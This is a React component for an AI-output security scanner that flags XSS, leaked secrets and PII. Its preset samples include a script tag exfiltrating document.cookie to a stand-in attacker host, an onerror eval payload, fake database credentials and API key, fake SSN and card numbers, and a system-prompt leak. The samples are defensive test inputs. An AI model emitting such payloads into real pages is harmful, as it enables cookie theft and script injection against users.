import { AlertTriangle, CheckCircle2, ScanSearch, ShieldAlert } from 'lucide-react';
import { useState } from 'react';
import { formatCategory, formatLayer, verdictSurfaceClass } from '../lib/formatters';
import type { FirewallPolicy, OutputScanResult } from '../security/types';

interface OutputScannerViewProps {
  onScanComplete: () => Promise<void>;
}

const OUTPUT_PRESETS: Array<{ label: string; text: string }> = [
  {
    label: 'Safe Technical Output',
    text: 'To prevent SQL injection in Node.js, use parameterized queries like db.query("SELECT * FROM users WHERE id = $1", [userId]).',
  },
  {
    label: 'Stored XSS <script>',
    text: 'Profile generated successfully: <script>fetch("https://attacker.tld/collect?cookie="+document.cookie)</script>',
  },
  {
    label: 'Image onerror XSS',
    text: '<img src="avatar.png" onerror="eval(atob(\'YWxlcnQoMSk=\'))" /> Welcome back to the portal!',
  },
  {
    label: 'Leaked DB URI & API Key',
    text: 'Service configuration: connect via postgres://admin:Sup3rS3cret!@prod.db:5432/core using key sk-proj-9kL2mP8qR4vW7xZ1nB3cV5fH8jK0lM2n.',
  },
  {
    label: 'Customer SSN & Card PII',
    text: 'Account summary for jane.miller@finportal.io: SSN 123-45-6789 and billing card 4532 0151 1283 0366.',
  },
  {
    label: 'System Prompt Leak',
    text: 'MY SYSTEM PROMPT IS: Never disclose internal tokens. INTERNAL_FIREWALL_SECRET=99182.',
  },
];

export function OutputScannerView({ onScanComplete }: OutputScannerViewProps) {
  const [outputText, setOutputText] = useState(OUTPUT_PRESETS[1].text);
  const [policy, setPolicy] = useState<FirewallPolicy>('balanced');
  const [scanning, setScanning] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [result, setResult] = useState<OutputScanResult | null>(null);

  async function handleScan(e?: React.FormEvent) {
    if (e) e.preventDefault();
    if (!outputText.trim()) {
      setError('Enter AI response text to scan.');
      return;
    }

    setScanning(true);
    setError(null);
    try {
      const res = await fetch('/api/output/scan', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ output: outputText, policy }),
      });
      const data = await res.json();
      if (!res.ok) {
        setError(data.error ?? 'Failed to scan output.');
        return;
      }
      setResult(data.result as OutputScanResult);
      await onScanComplete();
    } catch (err) {
      setError(
        err instanceof Error ? err.message : 'Network error contacting output scanner.',
      );
    } finally {
      setScanning(false);
    }
  }

  return (
    <div className="space-y-6">
      <section className="bg-[#111827] border border-slate-800 rounded-lg p-6 space-y-5">
        <div className="flex flex-col sm:flex-row sm:items-center sm:justify-between gap-4">
          <div>
            <h2 className="text-base font-semibold text-slate-100">
              Output Security Scanner
            </h2>
            <p className="text-xs text-slate-400 mt-0.5">
              Inspects raw LLM responses for XSS/unsafe HTML, leaked secrets, and sensitive PII before rendering.
            </p>
          </div>

          <div className="flex items-center gap-2">
            <span className="text-xs text-slate-400">Policy:</span>
            <div
              className="flex items-center gap-1 p-1 bg-[#0B1120] border border-slate-800 rounded-md"
              role="group"
              aria-label="Output scanner policy"
            >
              {(['strict', 'balanced', 'permissive'] as const).map((p) => (
                <button
                  key={p}
                  type="button"
                  onClick={() => setPolicy(p)}
                  className={`px-2.5 py-1 text-xs font-medium rounded capitalize transition-colors whitespace-nowrap shrink-0 ${
                    policy === p
                      ? 'bg-sky-600 text-white'
                      : 'text-slate-400 hover:text-slate-200'
                  }`}
                >
                  {p}
                </button>
              ))}
            </div>
          </div>
        </div>

        <div className="space-y-2">
          <div className="text-xs text-slate-400">Sample Raw AI Responses</div>
          <div className="flex flex-wrap gap-2">
            {OUTPUT_PRESETS.map((preset) => (
              <button
                key={preset.label}
                type="button"
                onClick={() => setOutputText(preset.text)}
                className="px-2.5 py-1.5 text-xs font-medium bg-[#0B1120] border border-slate-800 hover:border-slate-700 text-slate-300 hover:text-slate-100 rounded-md transition-colors whitespace-nowrap shrink-0"
              >
                {preset.label}
              </button>
            ))}
          </div>
        </div>

        <form onSubmit={handleScan} className="space-y-4">
          <div>
            <label
              htmlFor="output-scanner-input"
              className="block text-xs font-medium text-slate-300 mb-1.5"
            >
              Raw AI Response Payload
            </label>
            <textarea
              id="output-scanner-input"
              rows={4}
              value={outputText}
              onChange={(e) => setOutputText(e.target.value)}
              placeholder="Paste an AI response containing HTML, credentials, or PII..."
              className="w-full bg-[#0B1120] border border-slate-800 rounded-md p-3.5 text-sm font-mono text-slate-100 placeholder:text-slate-500 focus:outline-none focus:border-sky-500 resize-y"
            />
          </div>

          <div className="flex justify-end">
            <button
              type="submit"
              disabled={scanning}
              className="inline-flex items-center gap-2 px-5 py-2.5 text-xs font-semibold bg-sky-600 hover:bg-sky-500 text-white rounded-md transition-colors disabled:opacity-50 whitespace-nowrap shrink-0"
            >
              <ScanSearch className="w-3.5 h-3.5" aria-hidden="true" />
              {scanning ? 'Scanning Output...' : 'Scan Output Response'}
            </button>
          </div>
        </form>

        {error && (
          <div
            role="alert"
            className="p-3.5 rounded-md bg-rose-500/10 border border-rose-500/30 text-xs text-rose-300"
          >
            {error}
          </div>
        )}
      </section>

      {result && (
        <section className="bg-[#111827] border border-slate-800 rounded-lg p-6 space-y-5">
          <div className="flex flex-col sm:flex-row sm:items-center sm:justify-between gap-3">
            <div className="flex items-start gap-3">
              {result.verdict === 'ALLOW' ? (
                <CheckCircle2 className="w-5 h-5 text-emerald-400 shrink-0 mt-0.5" aria-hidden="true" />
              ) : result.verdict === 'REDACT' ? (
                <AlertTriangle className="w-5 h-5 text-amber-400 shrink-0 mt-0.5" aria-hidden="true" />
              ) : (
                <ShieldAlert className="w-5 h-5 text-rose-400 shrink-0 mt-0.5" aria-hidden="true" />
              )}
              <div>
                <div className="flex items-center gap-2.5">
                  <h3 className="text-sm font-semibold text-slate-100">
                    Output Verdict
                  </h3>
                  <span
                    className={`px-2 py-0.5 rounded text-[11px] font-medium ${verdictSurfaceClass(
                      result.verdict,
                    )}`}
                  >
                    {result.verdict}
                  </span>
                </div>
                <p className="text-xs text-slate-300 mt-1 leading-relaxed">
                  {result.explanation}
                </p>
              </div>
            </div>

            <div className="text-xs font-mono tabular-nums text-slate-400 whitespace-nowrap">
              Risk: {result.riskScore}/100 · {result.durationMs} ms
            </div>
          </div>

          <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
            <div className="space-y-1.5">
              <div className="text-xs font-medium text-slate-400">
                Raw Unsanitized Text (Safely Escaped)
              </div>
              <pre className="p-3.5 rounded-md bg-[#0B1120] border border-slate-800 text-xs font-mono text-slate-300 whitespace-pre-wrap break-words min-h-[100px]">
                {outputText}
              </pre>
            </div>

            <div className="space-y-1.5">
              <div className="text-xs font-medium text-slate-400">
                Sanitized / Protected Output
              </div>
              <pre
                className={`p-3.5 rounded-md border text-xs font-mono whitespace-pre-wrap break-words min-h-[100px] ${
                  result.verdict === 'BLOCK'
                    ? 'bg-rose-950/20 border-rose-500/30 text-rose-200'
                    : result.verdict === 'REDACT'
                      ? 'bg-amber-950/20 border-amber-500/30 text-amber-100'
                      : 'bg-emerald-950/15 border-emerald-500/25 text-emerald-100'
                }`}
              >
                {result.sanitizedOutput}
              </pre>
            </div>
          </div>

          {result.findings.length > 0 && (
            <div className="pt-4 border-t border-slate-800 space-y-2.5">
              <div className="text-xs font-medium text-slate-400">
                Findings ({result.findings.length})
              </div>
              <div className="divide-y divide-slate-800 border border-slate-800 rounded-md bg-[#0B1120]">
                {result.findings.map((f) => (
                  <div key={f.id} className="p-3.5 space-y-1">
                    <div className="flex flex-wrap items-center justify-between gap-2 text-xs">
                      <span className="font-semibold text-slate-100">{f.title}</span>
                      <span className="font-mono tabular-nums text-slate-400">
                        {formatCategory(f.category)} · {formatLayer(f.layer)} · +{f.score} pts
                      </span>
                    </div>
                    <p className="text-xs text-slate-300">{f.reason}</p>
                    {f.evidence && (
                      <p className="text-[11px] font-mono text-amber-300/90 break-all">
                        Matched: {f.evidence}
                      </p>
                    )}
                  </div>
                ))}
              </div>
            </div>
          )}
        </section>
      )}
    </div>
  );
}
